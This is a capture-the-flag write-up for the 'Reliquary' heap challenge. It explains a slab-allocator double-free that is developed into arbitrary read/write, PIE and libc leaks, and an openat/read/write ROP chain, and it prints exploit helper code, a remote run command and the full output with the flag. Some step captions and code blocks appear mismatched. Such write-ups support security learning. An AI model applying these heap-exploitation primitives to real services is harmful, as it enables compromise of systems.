# Reliquary

- **Team:** NotSoSad
- **Category:** PWN
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** RSA, ELF / Binary RE, Heap / ROP Pwn, SAT / Z3 Solver

## Challenge Description
> The target was a menu-driven x86-64 ELF using a custom slab allocator. A stale metadata pointer and double-free behavior allowed overlapping allocations. The overlap was developed into an arbitrary read/write primitive.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/PWN/reliquary)

## Triage & Core Vulnerability Summary
The target was a menu-driven x86-64 ELF using a custom slab allocator. A stale metadata pointer and double-free behavior allowed overlapping allocations. The overlap was developed into an arbitrary read/write primitive. The exploit then leaked PIE and libc addresses, located the active `main` stack frame using `environ`, and overwrote the saved return address with a ROP chain. The chain used `openat`, `read`, and `write` to retrieve `/flag.txt` without requiring `execve`.

The service exposed the following menu: The binary was a stripped x86-64 PIE executable. Its custom allocator used 48-byte (`0x30`) chunks and maintained a free-list head and allocation counter in global memory. Recovered PIE-relative global layout: The arena contained 256 chunks of 48 bytes (`256 × 48 = 0x3000`). The `discard` operation pushed both metadata and data chunks onto the free list but did not clear the relic table entry. This left stale pointers accessible and made repeated use of discarded entries possible.

**Core Mechanism:** **Allocator flaw and overlap construction** The allocator returned the free-list head and advanced the head using the first qword of the returned chunk. `discard` pushed the metadata chunk and its data chunk onto the free list but did not clear the corresponding table entry. The following sequence was used to create the overlapping state: After the first allocation, metadata occupied chunk C0 and data occupied C1. Discard placed C1 then C0 on the free list. The next forge reused C1 for new metadata and C0 for new data. The stale table entry still referred to C0.

## Chronological Investigation & Execution
### Step 1: Inspect the binary and allocator implementation.
The allocator, forge, inspect, reforge and discard routines were disassembled with commands including: This revealed the 48-byte chunk size, the free-list logic and the stale table pointer left behind by discard.

```bash
objdump -d -Mintel --start-address=0x11e9 --stop-address=0x1340 ./reliquary
   objdump -d -Mintel --start-address=0x15a9 --stop-address=0x1833 ./reliquary
```

- Screenshot: Handout Binary Info (`./evidence/reliquary/01-handout-binary-info.png`)

### Step 2: Create the free-list overlap.
The new metadata and old data chunks overlapped. Inspecting the stale entry disclosed a pointer into the PIE image.

```python
forge(1, b"A")
   discard(0)
   forge(16, p64(0) + p64(48))
```

*Output (Terminal Output 1):*
```text
[1]forge [2]inspect [3]reforge [4]discard [5]leave
```

- Screenshot: Slab Allocator Disasm (`./evidence/reliquary/02-slab-allocator-disasm.png`)

### Step 3: Calculate the PIE base.
Example runtime output from a successful run:

```python
leak = inspect(0, 48)
   meta_ptr = u64(leak[16:24])
   pie = meta_ptr - 0x40e0
```

*Output (Step Output):*
```text
[+] PIE base: 0x55ad43884000
```

- Screenshot: Libc Gadgets Verified (`./evidence/reliquary/03-libc-gadgets-verified.png`)

### Step 4: Leak libc through the GOT.
Example output:

```python
read_got = pie + 0x3fb8
   read_addr = u64(readmem(read_got, 8))
   libc.address = read_addr - libc.symbols["read"]
```

*Output (Step Output):*
```text
[+] read@libc: 0x70ba1f399760
   [+] libc base: 0x70ba1f285000
```

- Screenshot: Exploit Primitives Orw (`./evidence/reliquary/04-exploit-primitives-orw.png`)

### Step 5: Verify arbitrary write.
The exploit temporarily changed `optind` to `0x13371337`, read it back, and restored the original value:

```python
forge(1, b"A")
discard(0)
forge(16, p64(0) + p64(48))
```

*Output (Step Output):*
```text
[*] Stage 4: Testing arbitrary write
   [+] Arbitrary write VERIFIED
```

- Screenshot: Live Output Final Flag (`./evidence/reliquary/05-live-output-final-flag.png`)

### Step 6: Find and validate the main stack frame.
The script used `environ`, scanned for the saved `main` return context, and validated the canary and libc return address. Example output:

```python
def readmem(addr, size=48):
    assert 1 <= size <= 48
    payload = p64(0) + p64(size) + p64(addr) + p64(0) + b"\x00" * 16
    reforge(0, payload)
    return inspect(1, size)

def writemem(addr, data):
    assert 1 <= len(data) <= 48
    payload = p64(0) + p64(len(data)) + p64(addr) + p64(0) + b"\x00" * 16
    reforge(0, payload)
    reforge(1, data)
```

*Output (Step Output):*
```text
[*] Stage 5: Discovering main stack frame
   [+] Environment pointer: 0x7fff613ada58
   [*] Candidate: 0x7fff613ad920
   [*] Return: 0x70ba1f2aed90
   [*] Canary: 0x091dab96bb83cf00
   [+] Validated main frame: 0x7fff613ad920
   [+] Return slot: 0x7fff613ad938
```

### Step 7: Use ROP to read the flag file.
An earlier attempt to read `/flag` returned `-2` (`ENOENT`). Further reads of process metadata confirmed the process command line and filesystem context but did not expose the flag path. A later batched `openat` diagnostic identified `/flag.txt` as the path that opened successfully.

```bash
python3 exploit.py REMOTE HOST=20.207.193.56 PORT=9101
```

*Output (Step Output):*
```text
[+] Opening connection to 20.207.193.56 on port 9101: Done
   [*] Stage 1: Preparing allocator state
   [*] Stage 2: Leaking PIE
   [+] PIE base: 0x55ad43884000
   [*] Stage 3: Leaking libc
   [+] read@libc: 0x70ba1f399760
   [+] libc base: 0x70ba1f285000
   [*] Stage 4: Testing arbitrary write
   [+] Arbitrary write VERIFIED
   [*] Stage 5: Discovering main stack frame
   [+] Environment pointer: 0x7fff613ada58
   [*] Candidate: 0x7fff613ad920
   [*] Return: 0x70ba1f2aed90
   [*] Canary: 0x091dab96bb83cf00
   [+] Validated main frame: 0x7fff613ad920
   [+] Return slot: 0x7fff613ad938
   [*] Stage 6: Reading /flag.txt
   [*] ROP chain length: 280 bytes
   [+] Flag-reading chain written
   [+] Receiving all data: Done (4.02KB)
   [*] Closed connection to 20.207.193.56 port 9101

   [OUTPUT]

   > the doors close.
   BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}
```

## Verified Flag
```text
BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}
```

## Takeaway
Deterministic verification across all PWN stages recovered Reliquary.
